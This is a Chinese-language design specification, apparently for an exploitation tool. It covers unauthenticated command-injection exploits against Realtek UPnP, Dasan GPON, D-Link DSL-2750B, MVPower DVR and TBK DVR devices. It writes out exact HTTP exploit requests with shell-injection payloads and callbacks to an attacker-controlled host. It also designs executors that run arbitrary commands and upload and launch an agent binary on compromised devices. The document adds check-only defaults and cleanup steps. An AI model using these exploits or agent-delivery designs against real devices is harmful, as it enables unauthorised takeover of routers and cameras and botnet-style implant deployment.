| Ports / Protocols | `[52869]` / `["http"]`；**不写 4755** |
| RequiredAccess | `preauth`（CNA/CISA 描述为远程未授权；KEV 2023-09-18） |
| Reliability / Noise / DestructiveRisk | `medium` / `medium` / `low-to-medium`（可能短暂创建 NAT 端口映射；需要清理） |
| NeedsCallback / NeedsOutbound | `true` / `true`（blind 确认必须 callback 或 timing） |
| ExploitComplexity | `moderate` |

依据：[CVE-2014-8361](https://cveawg.mitre.org/api/cve/CVE-2014-8361)、Metasploit `realtek_miniigd_upnp_exec_noauth`、ZDI-15-155 / EDB-37169。

#### 3.2.2 Fingerprint（只读）

- `GET /picsdesc.xml`（Metasploit check 同路径），超时 5 s，限长 64 KiB，禁止跨 host/port 重定向。
- 可接受状态 `200/301/302`；`Server` 头匹配 `/miniupnpd\/1\.0 UPnP\/1\.0/i`（公开模块的判定）；`Product="Realtek miniigd UPnP candidate"`，置信度 0.6–0.75（该 Server 头并非 miniigd 独占，需低置信提示）。
- `Extra`: `status`、`server`、`wanipconnection_hint`（若描述中有 `WANIPConnection`/`WANIPConn1`）、`body_truncated`。
- 负例：普通 HTTP 80、无 UPnP 描述、`miniupnpd` 但无 WANIPConnection 服务 → 不 candidate 或仅低置信记录。

#### 3.2.3 Check（严格只读）

- 只在 Fingerprint 为 miniigd candidate 时运行。
- 仅允许 GET `/picsdesc.xml`（通常已由 Fingerprint 完成）与只读 GET `/wanipcn.xml?service=WANIPConn1`（若 reachable，只记录状态/是否返回 UPnP fault，绝不 POST）。**不发** `SOAPAction` 写动作、`NewInternalClient`、反引号。
- 判定：`Candidate=true, Vulnerable=false, Proof="fingerprint"`，Evidence 说明“miniupnpd-like UPnP 服务暴露；WANIPConn1 是否存在；未发送 AddPortMapping”。

#### 3.2.4 Exploit（仅显式启用）

1. 确认 candidate；要求 callback 或显式 `timing_allowed`；无则 `callback_required`。
2. 生成一次性 nonce；用受控命令替换 `NewInternalClient` 内容：
   - callback：使目标向 `http://<ADVERTISE>:<PORT>/<NONCE>` 发起一次请求（工具由 profile 决定）；
   - timing：命令为短 `sleep <1–2s>`；与相同请求、无注入值（如 `127.0.0.1`）的基线比较响应时延；最多两轮，避免把网关抖动当成功。
3. 请求（原始字段名固定）：

```http
POST /wanipcn.xml?service=WANIPConn1 HTTP/1.1
Host: <TARGET>:52869
Content-Type: text/xml
SOAPAction: urn:schemas-upnp-org:service:WANIPConnection:1#AddPortMapping
Content-Length: <LEN>

<?xml version="1.0"?>
<SOAP-ENV:Envelope xmlns:SOAP-ENV="http://schemas.xmlsoap.org/soap/envelope/" SOAP-ENV:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">
  <SOAP-ENV:Body>
    <m:AddPortMapping xmlns:m="urn:schemas-upnp-org:service:WANIPConnection:1">
      <NewLeaseDuration></NewLeaseDuration>
      <NewInternalClient>`<CONTROLLED_PROOF>`</NewInternalClient>
      <NewEnabled>1</NewEnabled>
      <NewExternalPort><EPHEMERAL_PORT></NewExternalPort>
      <NewRemoteHost></NewRemoteHost>
      <NewProtocol>TCP</NewProtocol>
      <NewInternalPort><EPHEMERAL_PORT></NewInternalPort>
    </m:AddPortMapping>
  </SOAP-ENV:Body>
</SOAP-ENV:Envelope>
```

4. `NewExternalPort`/`NewInternalPort` 使用每次尝试随机的 49152–65535 端口（或由 nonce 派生并记录），`NewLeaseDuration` 为空（按公开模块）；尽量让映射是短命/易删除。不要填实际管理端口或常见服务端口。
5. 响应：成功/错误码无论 200/500，均**不能单独证明命令执行**；必须 callback 收到本次 nonce 或 timing 显著且重复。若响应为 SOAP Fault 但 callback 已收到，仍可判执行成功（注入在构造/执行阶段）；若均无 → `no_execution_signal`；若 403/401 → `auth_required`。
6. 成功后尽力清理临时 NAT 映射：同一 URL/headers，`SOAPAction: ...#DeletePortMapping`，`m:DeletePortMapping` 包含 `NewRemoteHost`、`NewExternalPort`、`NewProtocol`，bounded timeout。即使清理失败也不要重复尝试超过 1 次；在 Evidence/Detail 记 `nat_cleanup_failed`，不要谎报“无副作用”。

#### 3.2.5 注入语法与参数化注意

- 公开 Metasploit 模块把 `` `#{cmd}` `` 放进 `NewInternalClient`；这是 blind 注入。`cmd` 必须来自固定模板与随机 nonce，不允许 job 直接传任意命令。
- XML 对 `&`、`<`、`>` 转义；反引号本身在 XML 中合法，但值会先经过 XML 解析；不要在证明模板中拼接未转义的 `&`（否则 SOAP 解析可能先断开）。
- 新端口随机化；避免 `NewInternalPort` 指向 80/443/52869；不设置 `NewLeaseDuration` 为长期值。
- 若用 callback，命令里的 URL 必须是受控 `AdvertiseHost`（仅 IP/合法主机名 + 端口 + 随机路径），禁止从 `Options` 注入任意主机；`CallbackListen` 只绑定回环/指定本地地址。

#### 3.2.6 Executor 与交付

- `RealtekOneWayExecutor`（kind `realtek-miniigd-blind`）只做 blind send，`Run` 无法返回 stdout；**不加入**白名单。
- 可选的 callback-output 版本需要每次 `Run` 把输出经回调带回；只有 mock 证明 `Run`/`Upload`/摘要校验/启动全部成立后，才增加 `realtek-miniigd-http` 或使用通用 `callback-http-shell` kind。P0 第一版建议只交付 candidate-plus-blind-proof，不承诺 Agent 投递。
- 若最终支持投递：先清理临时 NAT 映射，避免留下端口转发；agent 体积/架构门槛比协议更严格（多数 MIPS/ARM 低内存设备不适合 Go agent）。

#### 3.2.7 Cleanup

- 成功/失败都 best-effort 删除本次临时 `DeletePortMapping`（最多一次）；只删自己创建的端口映射。
- callback listener 关闭；若上传/写文件，仅删精确临时路径。

#### 3.2.8 Mock 与测试

- `GET /picsdesc.xml`：返回含 `WANIPConnection:1` 的描述，`Server: Linux/3.10 UPnP/1.0 miniupnpd/1.0`（或 `miniupnpd/1.0 UPnP/1.0` 变体）→ candidate；返回普通 nginx → 非 candidate。
- `GET /wanipcn.xml`：只读检查用，可返回 405；不允许触发命令。
- `POST /wanipcn.xml?service=WANIPConn1`：解析 `SOAPAction` 与 XML；核对 `NewInternalClient` 含反引号包裹的受控证明；模拟短延迟/向本地 callback 发一次 GET；**绝不调用 shell/iptables**。
- `DeletePortMapping`：记录调用并返回 200；测试清理成功与 500 两类。

测试用例：未授权 SOAP 写路径不在 Check 出现；`Candidate=true` 但 `Vulnerable=false`；Exploit 无 callback → `callback_required`；callback 成功 → `Success=true` 且 `Kind` 不在白名单；SOAP fault / 403 / 超时 / 畸形 XML / 超长、跨端口重定向；NAT cleanup 失败只记证据但不误报投递；确认请求中无硬编码 4755/默认口令。

---

### 3.3 `V-31-gpon-2018-10561-10562` — Dasan GPON

#### 3.3.1 元数据建议

| 字段 | 建议值 |
|---|---|
| PluginID / CVE | `V-31-gpon-2018-10561-10562` / `CVE-2018-10561 / CVE-2018-10562` |
| Title | `Dasan GPON auth bypass plus diag_Form dest_host command injection` |
| Component | Dasan GPON home routers / multi-OEM |
| Ports / Protocols | `[8080, 80]` / `["http"]`（8080 为公开默认管理口；80 为部署变体） |
| RequiredAccess | `preauth`（10561 认证绕过 + 10562 注入） |
| Reliability / Noise / DestructiveRisk | `high`（公开 PoC 稳定，但 OEM/路径大小写需 fallback） / `medium` / `low`（诊断结果写 `/tmp`；不改配置） |
| NeedsCallback / NeedsOutbound | `false` / `false`（结果可从 `diag.html` 读回） |
| ExploitComplexity | `moderate`（两阶段 + 轮询 + JS 字符串解析） |

依据：[CVE-2018-10561](https://cveawg.mitre.org/api/cve/CVE-2018-10561)、[CVE-2018-10562](https://cveawg.mitre.org/api/cve/CVE-2018-10562)、[EDB-44576](https://www.exploit-db.com/exploits/44576)、Ostorlab `cve_2018_10561.py`。

#### 3.3.2 路径参数核对

- 规范利用路径：`/GponForm/diag_Form?images/`（EDB-44576、Ostorlab）。
- CVE 文本同时出现 `/GponForm/diag_FORM?images/` 与 `/menu.html?images/`；插件内部维护只读候选路径表：`/GponForm/diag_Form`、`/GponForm/diag_FORM`、`/menu.html`、`/diag.html`。**不发送 `XForm=1`**；`XForm` 是页面表单名。
- `?images/` 是认证绕过后缀；EDB 的 `curl ... $1/GponForm/diag_Form?images/` 与 Ostorlab 一致。不要把 `images/` 当作文件路径去请求。

#### 3.3.3 Fingerprint（只读）

1. 基线 `GET /diag.html` 或 `/menu.html`（无 bypass），记录状态/长度/是否登录页（`password`/`login`/`username` 等弱信号，不能仅凭一个词判定）。
2. 只读 bypass 探测：`GET /diag.html?images/`、`GET /menu.html?images/`（各最多一次；2xx/3xx 由 `targetScopedClient` 限制同源）。
3. 识别：
   - 强：bypass 后 200 且 body 含 `diag_result`、`diag_Form`/`diag_FORM`、`XWebPageName`、`GPON`/`Dasan`/`GponForm` 等设备页面标记。
   - 中：返回 200 且标题/正文含 `GPON Home Gateway`/`Dasan`，但未确认 diag 页。
   - 若基线本来就是 200 且已含 `diag_result`（认证关闭/局域网），仍可 candidate，但在 Evidence 标记 `auth_bypass_not_distinguished`。
4. `Fingerprint.Extra` 记录 `bypass_suffix="images/"`、`diag_path`（命中的 `/GponForm/diag_Form` 或 `/GponForm/diag_FORM`）、`baseline_status`、`bypass_status`、`server`、`body_truncated`。置信度：强 0.85–0.9，中 0.55。

#### 3.3.4 Check（严格只读）

- 不 POST `diag_Form`、不发送 `dest_host`、不执行命令。
- `Candidate=true` 条件（同时满足）：
  1. Fingerprint 为 GPON/Dasan candidate；
  2. 至少一个 diag 路径在有/无 `?images/` 的正常页面形态中可达；
  3. `Vulnerable=false`，`Proof="auth_bypass"`（若基线 401/302→bypass 200 有保护的表单）或 `"fingerprint"`（认证关闭但 diag 页可达）。
- Evidence 示例：`candidate: GPON diag page reachable with ?images/ (baseline=302, bypass=200, diag_form=present); no POST/command sent; CVE-2018-10562 not yet confirmed`。
- P1 的独立“GPON 认证绕过”检测可以复用该只读逻辑，但只能报告认证绕过本身，不能借此宣称 RCE。

#### 3.3.5 Exploit（仅显式启用）

1. 确认 candidate 与 `diag_path`（`diag_Form` 优先；若 mock/目标返回 404 再试 `diag_FORM`，每个路径最多一次，避免枚举风暴）。
2. 生成 nonce `ATOMIC_GPON_<16hex>`。
3. POST（body 字段名按 EDB/Ostorlab 原样）：

```http
POST /GponForm/diag_Form?images/ HTTP/1.1
Host: <TARGET>:8080
Content-Type: application/x-www-form-urlencoded
Content-Length: <LEN>

XWebPageName=diag&diag_action=ping&wan_conlist=0&dest_host=%60echo%20<NONCE>%60%3Becho%20<NONCE>&ipv=0
```

   - 逻辑值：`dest_host` 为 `` `echo <NONCE>`;echo <NONCE> ``；同时给反引号与分号两种 shell 解析模式，是 EDB-44576 的经验做法；两条命令都只是 echo，重复无害。
   - 若目标只识别单模式，可配置 `injection_mode=backtick|semicolon|both`（默认 `both` 仅用于证明；不把用户输入作为命令）。
   - `XWebPageName=diag&diag_action=ping&wan_conlist=0&...&ipv=0` 为固定字段；不要漏 `ipv=0`（Ostorlab 与 EDB 均有）。
4. 轮询 `GET /diag.html?images/`（或 Fingerprint 命中的 bypass 路径），每 200 ms 一次，总预算 5 s；每次读限 32 KiB，禁止跨 host/port 重定向。
5. 解析 `diag_result`：
   - 先找到 `diag_result` 变量/字段（可能形如 `diag_result = "..."` 或 `var diag_result = '...'`），只在对应值内搜索本次 nonce；不要全页 `strings.Contains`。
   - 处理 JS 转义：`\n`、`\"`、`\'`、`\\`；HTML 实体若存在也只做一次受控反转义；最多迭代两次，防解析炸弹。
   - 看到 nonce 即 `Success=true`；若 200 但为登录/错误页、或只见旧 nonce → `no_execution_signal`；5 s 内未见 → `marker_not_observed` / `poll_timeout`。
6. 返回 `GPONExecutor`（kind `gpon-diag-http`），绑定 `diag_path` 与解析器。

#### 3.3.6 注入语法与参数化注意

- 该接口把 `dest_host` 拼进 ping 命令/脚本，命令输出保存在 `/tmp` 诊断结果，后由 `/diag.html` 返回。证明用短 `echo`，不需要真实 ping 外部地址；`dest_host` 的注入片段替代/附加在主机位置，避免依赖外部 DNS。
- 表单编码：空格 `%20`、反引号 `%60`、分号 `%3B`；Go 可用 `url.Values.Encode()`（空格会变 `+`，Ostorlab 的 requests 会用 `+`/`%60`，设备可接受）；若坚持与 EDB 一致，可构造 `%20`。关键是**不能二次编码**，且 `&`/`=` 在值内必须先编码。
- 每个命令的字面只允许 `[A-Za-z0-9_./-]` 与固定 shell 模板；nonce 十六进制；禁止从 Options 接受任意命令/URL。
- 轮询请求本身是只读 GET；不要删除 `/tmp` 中共享的诊断结果文件，以免破坏设备管理页面。

#### 3.3.7 Executor `gpon-diag-http`

- `Run(cmd)`：
  1. 新 begin/end nonce；对 `cmd` 的 shell 包装需适配该注入点（命令会先进入 `dest_host` 的 shell 替换），建议模板只用 echo/printf 标记和 `cmd 2>&1`；
  2. 用同一 POST 注入；
  3. 轮询 `/diag.html?images/`，从 `diag_result` 中解析 begin→end 之间 stdout，并解析 `$?`；
  4. 输出最多 64 KiB；若只见 begin 未见 end → `output_truncated`；若响应不稳定，不返回半截成功。
- `Upload`：按第 2.3 节分块；目标需 `base64 -d`；每次块追加到 `/tmp/.atomic-<nonce>.part`，最后 chmod/mv 到 worker 给定路径。若目标 BusyBox `base64` 只支持 `-d`/`-D`，先做只读探测或用 Executor 选项固定。
- `Close`：关闭状态；无持久连接可关。
- DeliveryReady：只读检查 `sha256sum`、`nohup`、`base64`、`uname -m`、`df -k /tmp`；不满足则不投递。

#### 3.3.8 Cleanup

- 证明/读取只产生诊断结果（设备自身缓存）；不主动删共享文件。若 Executor 创建 `/tmp/.atomic-*`，在 `Upload` 失败和 `Deliver` 失败路径删除精确路径。
- 无配置/无 NAT/无固件修改。

#### 3.3.9 Mock 与测试

Mock 路由：

- 基线 `/diag.html`、`/menu.html`：默认 302 → `/login.html`；带 `?images/` 时返回 200 含 `diag_result` 页面与表单 `XForm`/`XWebPageName`。另设“认证本来就关”的场景：基线即 200。
- `POST /GponForm/diag_Form?images/`：解析 `application/x-www-form-urlencoded`，检查固定字段；从 `dest_host` 中**仅**提取 `echo <ATOMIC_...>` 标记（不执行 shell）并把它写入 mock 的 `/tmp` 内存结果；若含 `sleep` 可模拟延迟；返回 200/空。
- `GET /diag.html?images/`：从内存结果渲染 `diag_result = "..."`（可含 JS 转义换行），测试解析；无结果时返回空模板。
- 负例：只认证绕过无注入（无标记）→ `no_execution_signal`；`diag_FORM` 大小写场景；补丁后 `?images/` 仍 302 → `auth_bypass_failed`；404 路径；错误字段缺失；超长响应；慢响应；跨端口重定向不跟随。

测试用例：Check 只发 GET、无 POST、无 `dest_host`；默认模式停在 `candidate`；Exploit 成功时 `Success=true`、Executor kind 为 `gpon-diag-http`；`Run("echo ...")`/`Run("printf ...")` 的 stdout 精确匹配；`Upload` 分块完整性（3 块以上）并通过 mock `sha256sum`；旧 nonce 不被接受；`diag_result` 转义/截断；轮询超时；`Close` 后执行拒绝；worker 端 `deliverySupportedKind("gpon-diag-http")=true` 的测试在校验通过后加入。

---

### 3.4 `V-32-dlink-dsl2750b-2016-20017` — D-Link DSL-2750B

#### 3.4.1 元数据建议

| 字段 | 建议值 |
|---|---|
| PluginID / CVE | `V-32-dlink-dsl2750b-2016-20017` / `CVE-2016-20017` |
| Title | `D-Link DSL-2750B login.cgi ayecli command injection` |
| Component | D-Link DSL-2750B；CNA：before 1.05；Metasploit：1.01–1.03 确定 |
| Ports / Protocols | `[80]` / `["http"]` |
| RequiredAccess | `preauth`（CNA/KEV） |
| Reliability / Noise / DestructiveRisk | `medium`（blind/版本） / `medium` / `low` |
| NeedsCallback / NeedsOutbound | `true` / `true`（默认 callback；timing 仅显式） |
| ExploitComplexity | `simple-to-moderate`（请求语法固定，但盲输出） |

依据：[CVE-2016-20017](https://cveawg.mitre.org/api/cve/CVE-2016-20017)、Metasploit `dlink_dsl2750b_exec_noauth`、EDB-44760、Full Disclosure 2016/02/53。

#### 3.4.2 Fingerprint（只读）

- `GET /ayefeaturesconvert.js`（Metasploit check 同路径），2xx 且 body 含 `DSL-2750`。
- 用正则 `var AYECOM_FWVER="([0-9]+\.[0-9]+)";` 提取版本；按数值解析（1.01/1.02/1.03 等），不要字典序比较字符串。
- `1.01–1.03`：`Product="D-Link DSL-2750B"`，`Version=fw`，置信度 0.85。`1.04`：低置信 candidate（0.45），`AffectedHint` 记录 CNA `before 1.05` 与 MSF 范围的差异；`>=1.05`：不 candidate。
- 可选只读 `GET /login.cgi`（无 query），仅记录登录页/路由；不把无 `cli` 的页面作为漏洞证据。

#### 3.4.3 Check（严格只读）

- 仅依赖上述只读 GET；不发送 `cli`、不调用 `ayecli`、不 `echo/sleep`。
- `Candidate=true` 当且仅当型号匹配且版本落在候选区间；`Vulnerable=false`，`Proof="fingerprint_version"`。
- Evidence 写明“版本/型号候选，未验证命令注入；CVE-2016-20017 需要主动证明”。

#### 3.4.4 Exploit（仅显式启用）

1. 确认 candidate；无 callback 且未显式允许 timing → `callback_required`。
2. 生成 nonce；构造逻辑命令 `echo <NONCE>`（或受控 callback 模板）。
3. 关键请求形态（Metasploit 原样）：

```text
GET /login.cgi?cli=<ENC("multilingual show';<CMD>'")>$
Host: <TARGET>
```

   - 解码后的逻辑形态：`cli=multilingual show';<CMD>'$`。末尾的 **`$` 是字面量**，追加在 percent-encoded 值之后，不能再被 URL 编码成 `%24`。
   - 先对 `multilingual show';<CMD>'` 做 RFC 3986 百分号编码（空格 `%20`、`'`=`%27`、`;`=`%3B`），再拼 `$`；用 `http.NewRequest` 构造时把 `RawQuery` 设为 `cli=<encoded>$`，避免 `url.Values.Encode` 重写。
   - 使用 GET；无 body、无认证头。
4. 成功判定：公开 EXP 是 blind；响应页面/状态不能证明执行。callback 收到本次 nonce 或 timing 达到阈值（建议先发一条良性基线，再发注入）才 `Success=true`。如果目标返回 401/403 → `auth_required`；连接失败/超时按公共错误分类。
5. 返回 `DSL2750BOneWayExecutor`（kind `dlink-dsl2750b-blind`）用于盲执行；不加入投递白名单。

#### 3.4.5 注入语法与参数化注意

- 根因是 `cli` 值直接拼入 `ayecli -c '<用户输入>'` 类似命令；公开 payload 通过 `multilingual show';<cmd>'` 跳出单引号，再由 `$` 收尾；Full Disclosure 示例把 `nc` 输出重定向到外带，证明其为 blind。
- 不要用 `ping` 参数、不要发 `/ping.cgi` 或猜测 `host=`；那会误导实现与 mock。
- 命令中若含 `/`、空格、分号，必须整体编码；`'` 不能裸露；nonce 仅十六进制。
- callback 模板同样只允许固定 `wget`/`busybox wget` 等受控形式，且目标可达性由 `PayloadSpec` 保证；不做默认口令登录。

#### 3.4.6 Executor 与投递

- blind one-way Executor 不满足 `Deliver` 的 `sha256sum` 读回要求，不能加入白名单。
- 若要投递，需要 callback-output 通道或发现 stdout 读回；当前公开资料不足以证明 stdout 回显，故 P0 第一版只做“Proof + one-way Executor”，状态 `exploited`，不承诺 `delivered`。

#### 3.4.7 Cleanup

- 首选证明不写文件；若 callback 模板写唯一 `/tmp/.atomic-*` 文件，删除精确路径；不修改 `ayecli` 配置、不重启、不恢复出厂。

#### 3.4.8 Mock 与测试

- `GET /ayefeaturesconvert.js`：版本 1.01/1.03 正向；1.04 低置信；1.05/2.0/其他型号负向。
- `GET /login.cgi`：解析 `RawQuery`，断言 `cli` 解码后以 `multilingual show';` 开头、包含本次 `echo <NONCE>` 或受控模板、以 `'` 结尾且 URL 以字面 `$` 结尾；不执行 shell。mock 可模拟延迟或向本地 callback 发一次 GET。
- 负例：无 `cli` 不触发；双编码（`%2520` 等）→ 不匹配；错误参数 `ping` 不触发；401 → `auth_required`；超时/畸形响应/跨端口重定向不跟随。
- tests：Check 日志无 `cli=`、无反引号/分号/`echo`；Candidate 仍 `Vulnerable=false`；Exploit 成功仅由本次 nonce/时延；`Kind` 非白名单；`Close` 后拒绝。

---

### 3.5 `V-33-mvpower-jaws-2016-20016` — MVPower DVR / JAWS webserver

#### 3.5.1 元数据建议

| 字段 | 建议值 |
|---|---|
| PluginID / CVE | `V-33-mvpower-jaws-2016-20016` / `CVE-2016-20016` |
| Title | `MVPower DVR JAWS /shell unauthenticated command execution` |
| Component | MVPower CCTV DVR：TV-7104HE 1.8.4 115215B9、TV-7108HE 等；其他固件 2014–2019 报告受影响 |
| Ports / Protocols | `[80]` / `["http"]`；Target.Port 按扫描实际端口，元数据不把所有变体端口写死 |
| RequiredAccess | `preauth`（CNA 描述未授权 root） |
| Reliability / Noise / DestructiveRisk | `high` / `low-to-medium` / `low`（仅 `echo`/短命令，文件仅自动清理） |
| NeedsCallback / NeedsOutbound | `false` / `false`（响应体直接回显） |
| ExploitComplexity | `trivial` |

依据：[CVE-2016-20016](https://cveawg.mitre.org/api/cve/CVE-2016-20016)、Metasploit `mvpower_dvr_shell_exec`（成功目标 `Server: JAWS/1.0`，测试于 TV-7104HE，成功后 `sysinfo` 为 ARMv7l）、EDB-41471。

#### 3.5.2 Fingerprint（只读）

- `GET /`（或 `/index.html` 只在 `/` 3xx 同源重定向时跟随），限长 64 KiB；记录 `Server`、`Title`、页面中 `MVPower`/`JAWS`/`DVR` 标记。
- 强指纹：`Server` 匹配 `/JAWS\/1\.0/i`（Metasploit 的 HttpFingerprint），置信度 0.75；再加页面 `MVPower`/`DVR` 标题提升到 0.9。
- 中指纹：页面含 `MVPower`/`TV-7104`/`TV-7108`，无 JAWS Server；0.55。
- 纯 `DVR` 或通用 `JAWS` 字样不能单独确认，只作低置信记录。

#### 3.5.3 Check（严格只读）

- 若 FP 强/中：只读 `GET /shell`（无 query、无命令）一次，记录状态；非 404/410 可认为入口存在。**不在 Check 里发 `echo` 查询。**
- 返回 `Candidate=true` iff（JAWS/MVPower 指纹）且（`/shell` 返回非 404/410，或强指纹+根页已足够）；`Vulnerable=false`，`Proof="fingerprint"`。
- 若 `/shell` 404/410 → 不 candidate（Evidence 区分“型号像但入口不存在”）。
- 注意：Metasploit 的 `check` 本身会发 `GET /shell?echo+<随机>` 并据响应判 Vulnerable；我们的设计把它归入 **Exploit 主动证明**，从而保证默认 `-CheckOnly` 不执行命令。二者检测能力等价，但副作用边界更严格。

#### 3.5.4 Exploit（仅显式启用）

1. 确认 candidate。
2. 生成 nonce `ATOMIC_MVP_<16hex>`；证明命令 `echo <NONCE>`。
3. 发送：

```http
GET /shell?<PERCENT_ENCODED_CMD> HTTP/1.1
Host: <TARGET>
Connection: Keep-Alive
```

   - Metasploit `execute_command` 使用 `Rex::Text.uri_encode(cmd, 'hex-all')`，即 **命令的每个字节都编码为 `%XX`**（含字母/数字）；例如 `echo ATOMIC_MVP_ab12` 的 query 是整串 `%65%63%68%6f...`，没有 `cmd=` 参数名。
   - 也可以像模块 `check` 那样发送 `echo+<marker>`；为统一与最大兼容，Executor 正式请求用全量编码，证明至少包含一次全量编码形式。
   - 不使用 POST/body；不添加认证头。
4. 读取响应体（上限 1 MiB，正常远小于）；若包含本次 nonce → `Success=true`，返回 `JAWSShellExecutor`（kind `mvpower-jaws-http`）。若 HTTP 200 但无 nonce → `no_execution_signal`；状态非 2xx/3xx → `http_status_error`。
5. 为命令加标记包裹：

```text
原始命令：cmd
包装命令：echo __ATOMIC_B_<nonce>__; { cmd; } 2>&1; echo __ATOMIC_E_<nonce>__:$?
```

   - 解析器只提取 begin 后、end 前的文本；尾部 `:$?` 解析退出码。若页面有 HTML 包装，也只会被隔离在标记外。
   - 命令里的 `;`、`{`、`}` 经全量百分号编码后传输，不会破坏 URL。

#### 3.5.5 注入语法与参数化注意

- `/shell` 直接执行 query 字符串；返回 root 输出（Metasploit `getuid` 显示 uid=0）。
- 证明/Executor 命令必须来自固定模板；`Run(cmd)` 的上层调用者是 worker/操作者可信代码，但仍要做长度/字符校验；禁止把 HTTP 请求参数中的任意值二次拼接后绕过编码。
- 不使用 `wget` 下载链接或落地二进制的内联命令；投递由 worker 的 `Upload` 分段完成，失败可追踪。

#### 3.5.6 Executor、Upload 与投递

- `Run`：全量编码包装命令，返回标记之间的 stdout 与退出码；`Close` 用 mutex+closed 标记。
- `Upload`：按 2.3 节 384 字节原始块（base64 约 512 字节，全量编码后约 1.5 KiB/请求）追加；`printf '%s' '<B64>' | base64 -d >> '<part>'`。仅在全部块成功、退出码均 0 后 chmod/mv；失败删 part。
- 限制：默认 `maxRaw=2 MiB`（可配置到 4 MiB 但需 mock/真实环境验证）；这是为防止把 12 MB agent 经弱 HTTPD 刷爆。若 artifact 超限，`DeliveryReady` 应先拒绝，而不是在插件里无限重试。
- `Kind` `mvpower-jaws-http` 通过 mock 全流程后加入 `deliverySupportedKind`。
- 目标固件 `sha256sum`/`nohup`/`base64` 兼容性由 `DeliveryReady` 探测；若 BusyBox 无 `nohup`，worker 可改用 `setsid`/子 shell 启动，但这是 worker 的显式升级，不在插件里静默替换。

#### 3.5.7 Cleanup

- 证明无文件；Upload 失败由 Executor 删除自己的 part；worker `Deliver` 失败调用 `rm -f -- '<remotePath>'`（只删上传路径）。插件 `Cleanup` 本身为 no-op。

#### 3.5.8 Mock 与测试

- `GET /`：`Server: JAWS/1.0`，body 含 `MVPower`/`<title>DVR Login</title>`；普通 `nginx`、`JAWS/1.0` 但 `/shell` 404 作负例。
- `GET /shell`：无 query 时返回 200 或模拟入口页；带 query 时只解析百分号解码后的命令，识别固定 `echo <ATOMIC_...>`/包裹模板，返回模拟 stdout（不回显命令本身到标记之间）；**禁止** `exec`/`system`/`sh`。
- mock 应记录 `r.URL.RawQuery`，断言字母也都被 `%XX` 编码；测试 `url.QueryEscape` 误用（空格 `+`）时给出提示。
- 测试：Candidate/Check 无 query；Exploit 证明成功并返回 kind；`Run("echo ...")` 返回关闭标记与退出码；Upload 3+ 块后 mock 计算的 SHA-256 与源一致；篡改一块导致 `Upload` 或 `sha256sum` 不一致并清理；大小超限拒绝；跨端口重定向不跟随；超时/畸形响应；`Close` 后调用失败。

---

### 3.6 `V-25-tbk-dvr-2024-3721` — TBK DVR（既有 check-only 升级）

#### 3.6.1 元数据建议

保留 `PluginID`（已有测试/仪表盘/数据库可能引用），升级语义：

| 字段 | 建议值 |
|---|---|
| PluginID / CVE | `V-25-tbk-dvr-2024-3721` / `CVE-2024-3721` |
| Title | `TBK DVR-4104/DVR-4216 device.rsp command injection (active-proof capable)` |
| Component | TBK DVR-4104 / DVR-4216（以及 rebadged OEM），固件截至 20240412；公开在野活动见 RondoDox/Nexcorium |
| Ports / Protocols | `[80, 8080]` / `["http"]`；端口映射可任意，Target.Port 为准 |
| RequiredAccess | `authenticated`（CNA CVSS 6.3 PR:L），AffectedHint 必须写：公开 PoC 仅用固定 `Cookie: uid=1`、**无口令**，实践上接近未授权；插件不尝试用户名/口令，只发固定 cookie |
| Reliability / Noise / DestructiveRisk | `high`（有直接回显、在野稳定） / `medium` / `low`（证明只执行 echo） |
| NeedsCallback / NeedsOutbound | `false` / `false` |
| ExploitComplexity | `trivial` |

#### 3.6.2 公开事实核对

- CVE 记录：[CVE-2024-3721](https://cveawg.mitre.org/api/cve/CVE-2024-3721)，入口 `/device.rsp?opt=sys&cmd=___S_O_S_T_R_E_A_MAX___`，参数 `mdb`/`mdc` 进入 OS command。
- 公开 PoC：[netsecfish/tbk_dvr_command_injection](https://github.com/netsecfish/tbk_dvr_command_injection)；README 的示例是 `mdb=sos&mdc=<URL_ENCODED_SHELL_COMMAND>`，并注明 `Cookie: uid=1`。
- PoC 截图与蜜罐捕获（gelusus/wxvl 2025-07）显示实际请求行：

```http
POST /device.rsp?opt=sys&cmd=___S_O_S_T_R_E_A_MAX___&mdb=sos&mdc=<PERCENT_ENCODED_CMD> HTTP/1.1
Host: <TARGET>:<PORT>
Cookie: uid=1
Content-Length: 0
```

  响应 `HTTP/1.0 200 OK`，`Server: GNU rsp/1.0`，正文含命令输出（PoC 用目录列表/文件测试；示例命令只做 `echo`），末尾附带 `unknown operator:<mdc 原值>` 之类的错误行。截图证明 **stdout 可取回**，且入口为 POST 空 body（README 的 curl 无 `-d` 不代表真实 PoC 是 GET）。
- 现有插件仅识别 `device.rsp` + DVR 标题/TBK；建议 Fingerprint 增加 `Server: GNU rsp/1.0` 作为强信号，但不把仅此 header 当作型号确认。

#### 3.6.3 Fingerprint（只读，保留并增强）

- 继续 `GET /`（限 64 KiB、同源重定向 ≤3），2xx 才解析产品标记；现有 `device.rsp`/DVR 标题/TBK 逻辑保持，回归测试兼容。
- 新增 `Server` 精确匹配 `GNU rsp/1.0`（大小写不敏感）→ `Extra["gnu_rsp"]="true"`；与 `device.rsp` 同时出现时置信度提高到 0.9；仅服务器头无页面标记时置信度 0.55。
- `Banner` 仍截断 256 字节；`body_truncated` 记录。

#### 3.6.4 Check（严格只读候选）

- 前置 FP Product `TBK DVR`；只发 `GET /device.rsp`（无 query、无 cookie、无自定义 auth）；404/410 → 不 candidate；其他状态（200/400/401/403 等）→ `Candidate=true`。
- 返回 `Vulnerable=false, Candidate=true, Proof="fingerprint"`，Evidence 说明未发 `cmd/mdb/mdc`、未执行命令。
- 现有测试 `TestTBKDVRCheckOnlyCandidate` 的 check 部分可保留；其中“Exploit 零请求/check_only”断言必须改为按模式拆分（见测试）。

#### 3.6.5 Exploit（仅显式启用）

1. 确认 candidate 与 Target.Port 非 0。
2. 生成 nonce；证明命令建议 `echo <NONCE>`。为与真实 PoC 兼容，可在模板中用无害 `echo;echo <NONCE>`（截图显示首部 `echo;echo ...` 形态；多一个 echo 仅多一行空输出）。不要写 `/var/example.txt`、`rm`、`chmod 777 *` 或下载远端文件。
3. 发送唯一主动请求（query 字段顺序固定，值全部百分号编码，空格 `%20`）：

```http
POST /device.rsp?opt=sys&cmd=___S_O_S_T_R_E_A_MAX___&mdb=sos&mdc=echo%20<NONCE> HTTP/1.1
Host: <TARGET>:<PORT>
Cookie: uid=1
Content-Length: 0
```

   - `mdc` 用 RFC 3986 编码（字母可不编，但空格必须是 `%20`、`;`=`%3B`、`/`=`%2F`、`>`=`%3E`）；构造 `RawQuery`，防止 `+` 或二次编码。
